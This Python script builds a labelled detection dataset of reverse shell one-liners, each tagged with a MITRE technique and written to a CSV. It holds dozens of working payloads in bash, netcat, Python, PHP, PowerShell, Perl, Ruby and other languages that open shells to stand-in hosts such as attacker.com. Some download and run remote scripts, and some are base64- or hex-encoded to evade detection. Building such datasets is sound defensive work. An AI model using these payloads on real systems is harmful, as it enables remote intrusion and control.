#!/usr/bin/env python3
"""
Reverse Shell Payload Generator
Creates comprehensive reverse shell payloads for cybersecurity dataset
"""

import pandas as pd
import csv

class ReverseShellGenerator:
    def __init__(self):
        self.reverse_shells = []
        
    def generate_bash_shells(self):
        """Generate Bash reverse shell payloads"""
        bash_shells = [
            # Basic bash reverse shells
            "bash -i >& /dev/tcp/attacker.com/4444 0>&1",
            "bash -c 'bash -i >& /dev/tcp/10.10.10.10/4444 0>&1'",
            "bash -i >& /dev/tcp/192.168.1.100/4444 0>&1",
            "exec 5<>/dev/tcp/attacker.com/4444;cat <&5 | while read line; do $line 2>&5 >&5; done",
            "0<&196;exec 196<>/dev/tcp/attacker.com/4444; sh <&196 >&196 2>&196",
            
            # Alternative bash methods
            "/bin/bash -i >& /dev/tcp/attacker.com/4444 0>&1",
            "sh -i >& /dev/tcp/attacker.com/4444 0>&1",
            "/bin/sh -i >& /dev/tcp/192.168.1.100/4444 0>&1",
            "bash -c 'exec bash -i &>/dev/tcp/attacker.com/4444 <&1'",
            "bash -c 'sh -i >& /dev/tcp/evil.com/4444 0>&1'",
            
            # Advanced bash techniques
            "exec 5<>/dev/tcp/attacker.com/4444;while read line 0<&5; do $line 2>&5 >&5; done",
            "bash -c '{echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9hdHRhY2tlci5jb20vNDQ0NCAwPiYx}|{base64,-d}|{bash,-i}'",
            "bash -c 'exec 3<>/dev/tcp/attacker.com/4444; cat <&3 | while read line; do $line >&3 2>&3; done'",
            "/bin/bash -l > /dev/tcp/attacker.com/4444 0<&1 2>&1",
            "bash -i 2>&1 | nc attacker.com 4444",
        ]
        
        for shell in bash_shells:
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': 'T1059.004',
                'Label': 'Malicious',
                'Description': 'Bash reverse shell attempt'
            })

    def generate_netcat_shells(self):
        """Generate Netcat reverse shell payloads"""
        netcat_shells = [
            # Standard netcat
            "nc -e /bin/sh attacker.com 4444",
            "nc -e /bin/bash attacker.com 4444",
            "nc -c /bin/sh attacker.com 4444",
            "nc -c /bin/bash attacker.com 4444",
            "nc attacker.com 4444 -e /bin/bash",
            "nc 192.168.1.100 4444 -e /bin/sh",
            
            # Netcat without -e flag
            "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc attacker.com 4444 >/tmp/f",
            "mknod /tmp/backpipe p && nc attacker.com 4444 0</tmp/backpipe | /bin/bash 1>/tmp/backpipe",
            "nc attacker.com 4444|/bin/sh|nc attacker.com 4445",
            "rm -f /tmp/p; mknod /tmp/p p && nc attacker.com 4444 0</tmp/p | /bin/bash > /tmp/p 2>&1",
            
            # Netcat variations
            "netcat -e /bin/sh attacker.com 4444",
            "ncat -e /bin/bash attacker.com 4444",
            "/usr/bin/nc -e /bin/bash attacker.com 4444",
            "nc.exe -e cmd.exe attacker.com 4444",
            "nc -lvnp 4444 -e /bin/bash",
        ]
        
        for shell in netcat_shells:
            mitre_code = 'T1059.003' if 'cmd.exe' in shell or '.exe' in shell else 'T1059.004'
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': mitre_code,
                'Label': 'Malicious',
                'Description': 'Netcat reverse shell attempt'
            })

    def generate_python_shells(self):
        """Generate Python reverse shell payloads"""
        python_shells = [
            # Python 2 & 3 compatible
            "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"attacker.com\",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
            "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.1.100\",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
            
            # Python with os.system
            "python -c 'import os,socket,subprocess;s=socket.socket();s.connect((\"attacker.com\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.run([\"/bin/sh\"])'",
            "python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"evil.com\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/sh\")'",
            
            # Python one-liners
            "python -c 'exec(__import__(\"base64\").b64decode(\"aW1wb3J0IG9zLHNvY2tldDtzbz1zb2NrZXQuc29ja2V0KCk7c28uY29ubmVjdCgoXCJhdHRhY2tlci5jb21cIiw0NDQ0KSk7b3MuZHVwMihzby5maWxlbm8oKSwwKTtvcy5kdXAyKHNvLmZpbGVubygpLDEpO29zLmR1cDIoc28uZmlsZW5vKCksMik7b3Muc3lzdGVtKFwiL2Jpbi9iYXNoXCIp\").decode())'",
            "python -c 'import socket,threading,subprocess;s=socket.socket();s.connect((\"attacker.com\",4444));def e(d):subprocess.run(d,shell=True,stdout=s.makefile(\"wb\"),stderr=s.makefile(\"wb\"));threading.Thread(target=e,args=(input().strip(),)).start()'",
            
            # Windows Python
            "python.exe -c 'import socket,subprocess;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"attacker.com\",4444));subprocess.call([\"cmd.exe\"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'",
            "python -c 'import socket,subprocess,os,threading,sys;s=socket.socket();s.connect((\"192.168.1.100\",4444));def run():while True:subprocess.run(s.recv(1024).decode().strip(),shell=True,stdout=s.makefile(\"w\"),stderr=s.makefile(\"w\"));run()'",
        ]
        
        for shell in python_shells:
            mitre_code = 'T1059.003' if 'cmd.exe' in shell or 'python.exe' in shell else 'T1059.006'
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': mitre_code,
                'Label': 'Malicious',
                'Description': 'Python reverse shell attempt'
            })

    def generate_php_shells(self):
        """Generate PHP reverse shell payloads"""
        php_shells = [
            # PHP socket reverse shells
            "php -r '$sock=fsockopen(\"attacker.com\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "php -r '$s=fsockopen(\"192.168.1.100\",4444);shell_exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "php -r '$s=fsockopen(\"evil.com\",4444);`/bin/sh -i <&3 >&3 2>&3`;'",
            "php -r '$s=fsockopen(\"attacker.com\",4444);system(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "php -r '$s=fsockopen(\"attacker.com\",4444);passthru(\"/bin/sh -i <&3 >&3 2>&3\");'",
            
            # PHP proc_open reverse shells
            "php -r '$sock=fsockopen(\"attacker.com\",4444);$proc=proc_open(\"/bin/sh -i\", array(0=>$sock, 1=>$sock, 2=>$sock),$pipes);'",
            "php -r '$p = array(array(\"pipe\",\"r\"),array(\"pipe\",\"w\"),array(\"pipe\",\"w\"));$h = proc_open(\"/bin/bash\",$p,$pipes);$s = fsockopen(\"attacker.com\",4444);while(!feof($s)) { fwrite($pipes[0],fread($s,2048)); fwrite($s,fread($pipes[1],2048)); }'",
            
            # Alternative PHP methods
            "php -r 'exec(\"nc -e /bin/bash attacker.com 4444\");'",
            "php -r 'system(\"bash -i >& /dev/tcp/attacker.com/4444 0>&1\");'",
            "<?php exec(\"/bin/bash -c 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'\");?>",
            "<?php system(\"nc -e /bin/bash attacker.com 4444\");?>",
            "<?php shell_exec(\"bash -i >& /dev/tcp/192.168.1.100/4444 0>&1\");?>",
        ]
        
        for shell in php_shells:
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': 'T1059.006',  # Using Python MITRE for scripting
                'Label': 'Malicious',
                'Description': 'PHP reverse shell attempt'
            })

    def generate_powershell_shells(self):
        """Generate PowerShell reverse shell payloads"""
        powershell_shells = [
            # PowerShell TCP reverse shells
            "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('attacker.com',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"",
            
            # PowerShell one-liners
            "powershell -nop -exec bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/shell.ps1')\"",
            "powershell.exe -nop -w hidden -c \"$client = New-Object System.Net.Sockets.TCPClient('192.168.1.100',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"",
            
            # Base64 encoded PowerShell
            "powershell -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAYQB0AHQAYQBjAGsAZQByAC4AYwBvAG0AIgAsADQANAA0ADQAKQA=",
            
            # Alternative PowerShell methods
            "powershell -c \"& {$client = New-Object Net.Sockets.TCPClient('attacker.com',4444); $stream = $client.GetStream(); $writer = new-object System.IO.StreamWriter($stream); $buffer = new-object System.Byte[] 1024; $encoding = new-object System.Text.AsciiEncoding; do { $read = $stream.Read($buffer, 0, 1024); $out = $encoding.GetString($buffer, 0, $read); try { $result = Invoke-Expression -command $out 2>&1 | Out-String} catch {$result = $_.Exception.Message}; $writer.WriteLine($result); $writer.Flush() } while ($client.Connected); $writer.close(); $client.close()}\"",
            "powershell -Command \"& {(New-Object System.Net.WebClient).DownloadFile('http://attacker.com/nc.exe','nc.exe'); ./nc.exe -e cmd.exe attacker.com 4444}\"",
            
            # PowerShell with cmd
            "powershell -c \"Start-Process cmd -ArgumentList '/c nc.exe -e cmd.exe attacker.com 4444' -WindowStyle Hidden\"",
            "powershell \"IEX(New-Object Net.WebClient).downloadString('http://attacker.com/Invoke-PowerShellTcp.ps1')\"",
        ]
        
        for shell in powershell_shells:
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': 'T1059.001',  # PowerShell
                'Label': 'Malicious',
                'Description': 'PowerShell reverse shell attempt'
            })

    def generate_perl_shells(self):
        """Generate Perl reverse shell payloads"""
        perl_shells = [
            # Standard Perl reverse shells
            "perl -e 'use Socket;$i=\"attacker.com\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
            "perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in(4444,inet_aton(\"192.168.1.100\")));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/bash -i\");'",
            
            # Perl one-liners
            "perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,\"attacker.com:4444\");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'",
            "perl -e 'use IO::Socket;$s=new IO::Socket::INET(PeerAddr=>\"evil.com\",PeerPort=>4444,Proto=>\"tcp\");open(STDIN,\"<&\".$s->fileno());open(STDOUT,\">&\".$s->fileno());open(STDERR,\">&\".$s->fileno());exec(\"/bin/bash\");'",
            
            # Windows Perl
            "perl.exe -e \"use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname('tcp'));connect(S,sockaddr_in(4444,inet_aton('attacker.com')));open(STDIN,'>&S');open(STDOUT,'>&S');open(STDERR,'>&S');exec('cmd.exe');\"",
            "perl -e 'use Socket;$i=\"attacker.com\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");system(\"cmd.exe\");};'"
        ]
        
        for shell in perl_shells:
            mitre_code = 'T1059.003' if 'cmd.exe' in shell or 'perl.exe' in shell else 'T1059.004'
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': mitre_code,
                'Label': 'Malicious',
                'Description': 'Perl reverse shell attempt'
            })

    def generate_ruby_shells(self):
        """Generate Ruby reverse shell payloads"""
        ruby_shells = [
            # Ruby reverse shells
            "ruby -rsocket -e'f=TCPSocket.open(\"attacker.com\",4444).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
            "ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"192.168.1.100\",\"4444\");while(cmd=c.gets);IO.popen(cmd,\"r\"){|io|c.print io.read}end'",
            "ruby -rsocket -e 'c=TCPSocket.new(\"evil.com\",\"4444\");while(cmd=c.gets);IO.popen(cmd.chomp,\"r\"){|io|c.print io.read};end'",
            "ruby -rsocket -e'spawn(\"sh\",[:in,:out,:err]=>TCPSocket.new(\"attacker.com\",4444))'",
            
            # Ruby Windows
            "ruby.exe -rsocket -e'f=TCPSocket.open(\"attacker.com\",4444).to_i;exec sprintf(\"cmd.exe <&%d >&%d 2>&%d\",f,f,f)'",
            "ruby -rsocket -e 'c=TCPSocket.new(\"attacker.com\",\"4444\");while(cmd=c.gets);IO.popen(cmd,\"r\"){|io|c.print io.read}end'"
        ]
        
        for shell in ruby_shells:
            mitre_code = 'T1059.003' if 'cmd.exe' in shell or 'ruby.exe' in shell else 'T1059.004'
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': mitre_code,
                'Label': 'Malicious',
                'Description': 'Ruby reverse shell attempt'
            })

    def generate_misc_shells(self):
        """Generate miscellaneous reverse shell payloads"""
        misc_shells = [
            # Telnet reverse shells
            ("mknod /tmp/backpipe p && telnet attacker.com 4444 0</tmp/backpipe | /bin/bash 1>/tmp/backpipe", "T1059.004", "Telnet reverse shell attempt"),
            ("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet attacker.com 4444 >/tmp/f", "T1059.004", "Telnet FIFO reverse shell attempt"),
            
            # Socat reverse shells
            ("socat tcp-connect:attacker.com:4444 exec:/bin/bash,pty,stderr,setsid,sigint,sane", "T1059.004", "Socat reverse shell attempt"),
            ("socat TCP:attacker.com:4444 EXEC:/bin/sh", "T1059.004", "Socat TCP reverse shell attempt"),
            ("socat file:`tty`,raw,echo=0 tcp:attacker.com:4444", "T1059.004", "Socat TTY reverse shell attempt"),
            
            # Node.js reverse shells
            ("node -e \"require('child_process').spawn('sh', ['-c', 'sh -i >& /dev/tcp/attacker.com/4444 0>&1'])\"", "T1059.007", "Node.js reverse shell attempt"),
            ("node -e \"var net = require('net'), cp = require('child_process'), sh = cp.spawn('/bin/sh', []); var client = new net.Socket(); client.connect(4444, 'attacker.com', function(){ client.pipe(sh.stdin); sh.stdout.pipe(client); sh.stderr.pipe(client); });\"", "T1059.007", "Node.js TCP reverse shell attempt"),
            
            # Java reverse shells
            ("java -cp .:$JAVA_HOME/lib/dt.jar:$JAVA_HOME/lib/tools.jar ReverseShell attacker.com 4444", "T1059.007", "Java reverse shell attempt"),
            ("r = Runtime.getRuntime(); p = r.exec([\"/bin/bash\",\"-c\",\"exec 5<>/dev/tcp/attacker.com/4444;cat <&5 | while read line; do \\$line 2>&5 >&5; done\"] as String[]); p.waitFor()", "T1059.007", "Java Runtime reverse shell attempt"),
            
            # Lua reverse shells
            ("lua -e \"require('socket');require('os');t=socket.tcp();t:connect('attacker.com','4444');os.execute('/bin/sh -i <&3 >&3 2>&3');\"", "T1059.004", "Lua reverse shell attempt"),
            ("lua5.1 -e 'local host, port = \"attacker.com\", 4444 local socket = require(\"socket\") local tcp = assert(socket.tcp()) tcp:connect(host, port); while true do local s, status, partial = tcp:receive() local f = io.popen(s, \"r\") local s = f:read(\"*a\") f:close() tcp:send(s) if status == \"closed\" then break end end tcp:close()'", "T1059.004", "Lua TCP reverse shell attempt"),
            
            # Golang reverse shells
            ("echo 'package main;import\"os/exec\";import\"net\";func main(){c,_:=net.Dial(\"tcp\",\"attacker.com:4444\");cmd:=exec.Command(\"/bin/sh\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go", "T1059.004", "Golang reverse shell attempt"),
            
            # AWK reverse shells
            ("awk 'BEGIN {s = \"/inet/tcp/0/attacker.com/4444\"; while(42) { do{ printf \"shell>\" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != \"exit\") close(s); }}' /dev/null", "T1059.004", "AWK reverse shell attempt")
        ]
        
        for shell, mitre, description in misc_shells:
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': mitre,
                'Label': 'Malicious',
                'Description': description
            })

    def generate_encoded_shells(self):
        """Generate base64 and encoded reverse shell payloads"""
        encoded_shells = [
            # Base64 encoded shells
            ("echo YmFzaCAtaSA+JiAvZGV2L3RjcC9hdHRhY2tlci5jb20vNDQ0NCAwPiYx | base64 -d | bash", "T1059.004", "Base64 encoded bash reverse shell"),
            ("echo 'bash -i >& /dev/tcp/attacker.com/4444 0>&1' | base64 -w 0 | xargs -I {} bash -c 'echo {} | base64 -d | bash'", "T1059.004", "Base64 piped bash reverse shell"),
            
            # Hex encoded shells
            ("echo '6261736820266920676720262f6465762f7463702f61747461636b65722e636f6d2f3434343420303e2631' | xxd -r -p | bash", "T1059.004", "Hex encoded bash reverse shell"),
            
            # URL encoded shells
            ("bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2Fattacker.com%2F4444%200%3E%261%27", "T1059.004", "URL encoded bash reverse shell"),
            
            # Double encoded
            ("echo $(echo YmFzaCAtaSA+JiAvZGV2L3RjcC9hdHRhY2tlci5jb20vNDQ0NCAwPiYx | base64 -d) | base64 -d | bash", "T1059.004", "Double base64 encoded reverse shell")
        ]
        
        for shell, mitre, description in encoded_shells:
            self.reverse_shells.append({
                'Payload': shell,
                'Signature': 'Reverse Shell',
                'AttackType': 'Reverse Shell Execution',
                'Severity': 'Critical',
                'MITRE': mitre,
                'Label': 'Malicious',
                'Description': description
            })

    def generate_all_shells(self):
        """Generate all types of reverse shells"""
        print("Generating Bash reverse shells...")
        self.generate_bash_shells()
        
        print("Generating Netcat reverse shells...")
        self.generate_netcat_shells()
        
        print("Generating Python reverse shells...")
        self.generate_python_shells()
        
        print("Generating PHP reverse shells...")
        self.generate_php_shells()
        
        print("Generating PowerShell reverse shells...")
        self.generate_powershell_shells()
        
        print("Generating Perl reverse shells...")
        self.generate_perl_shells()
        
        print("Generating Ruby reverse shells...")
        self.generate_ruby_shells()
        
        print("Generating miscellaneous reverse shells...")
        self.generate_misc_shells()
        
        print("Generating encoded reverse shells...")
        self.generate_encoded_shells()

    def add_to_existing_dataset(self, existing_csv_path):
        """Add reverse shell payloads to existing dataset"""
        print(f"Loading existing dataset from {existing_csv_path}...")
        
        # Load existing dataset
        existing_df = pd.read_csv(existing_csv_path)
        print(f"Existing dataset has {len(existing_df)} entries")
        
        # Convert reverse shells to DataFrame
        reverse_shells_df = pd.DataFrame(self.reverse_shells)
        print(f"Generated {len(reverse_shells_df)} reverse shell payloads")
        
        # Combine datasets
        combined_df = pd.concat([existing_df, reverse_shells_df], ignore_index=True)
        
        # Remove duplicates based on payload content
        initial_count = len(combined_df)
        combined_df['payload_lower'] = combined_df['Payload'].str.lower().str.strip()
        combined_df = combined_df.drop_duplicates(subset=['payload_lower'], keep='first')
        combined_df = combined_df.drop('payload_lower', axis=1)
        
        final_count = len(combined_df)
        duplicates_removed = initial_count - final_count
        
        # Save updated dataset
        combined_df.to_csv(existing_csv_path, index=False)
        
        print(f"Updated dataset saved with {final_count} total entries")
        print(f"Added {len(reverse_shells_df)} new reverse shell payloads")
        print(f"Removed {duplicates_removed} duplicates")
        
        # Print summary of reverse shell additions
        print("\n=== REVERSE SHELL PAYLOAD SUMMARY ===")
        print(f"MITRE Technique Distribution:")
        mitre_counts = reverse_shells_df['MITRE'].value_counts()
        for mitre, count in mitre_counts.items():
            technique_name = {
                'T1059.001': 'PowerShell',
                'T1059.003': 'Windows Command Shell',
                'T1059.004': 'Unix Shell',
                'T1059.006': 'Python',
                'T1059.007': 'JavaScript/Node.js'
            }.get(mitre, 'Other')
            print(f"  {mitre} ({technique_name}): {count}")
        
        print(f"\nPayload Types Added:")
        shell_types = {
            'bash': len([s for s in self.reverse_shells if 'bash' in s['Description'].lower()]),
            'netcat': len([s for s in self.reverse_shells if 'netcat' in s['Description'].lower()]),
            'python': len([s for s in self.reverse_shells if 'python' in s['Description'].lower()]),
            'php': len([s for s in self.reverse_shells if 'php' in s['Description'].lower()]),
            'powershell': len([s for s in self.reverse_shells if 'powershell' in s['Description'].lower()]),
            'perl': len([s for s in self.reverse_shells if 'perl' in s['Description'].lower()]),
            'ruby': len([s for s in self.reverse_shells if 'ruby' in s['Description'].lower()]),
            'other': len([s for s in self.reverse_shells if not any(x in s['Description'].lower() for x in ['bash', 'netcat', 'python', 'php', 'powershell', 'perl', 'ruby'])])
        }
        
        for shell_type, count in shell_types.items():
            if count > 0:
                print(f"  {shell_type.capitalize()}: {count}")
        
        return combined_df

if __name__ == "__main__":
    generator = ReverseShellGenerator()
    generator.generate_all_shells()
    
    # Add to existing dataset
    existing_csv = '/workspaces/codespaces-blank/payload_dataset.csv'
    updated_df = generator.add_to_existing_dataset(existing_csv)
    
    print(f"\n✅ Reverse shell payloads successfully added to {existing_csv}")
    print(f"Final dataset contains {len(updated_df)} total payloads")
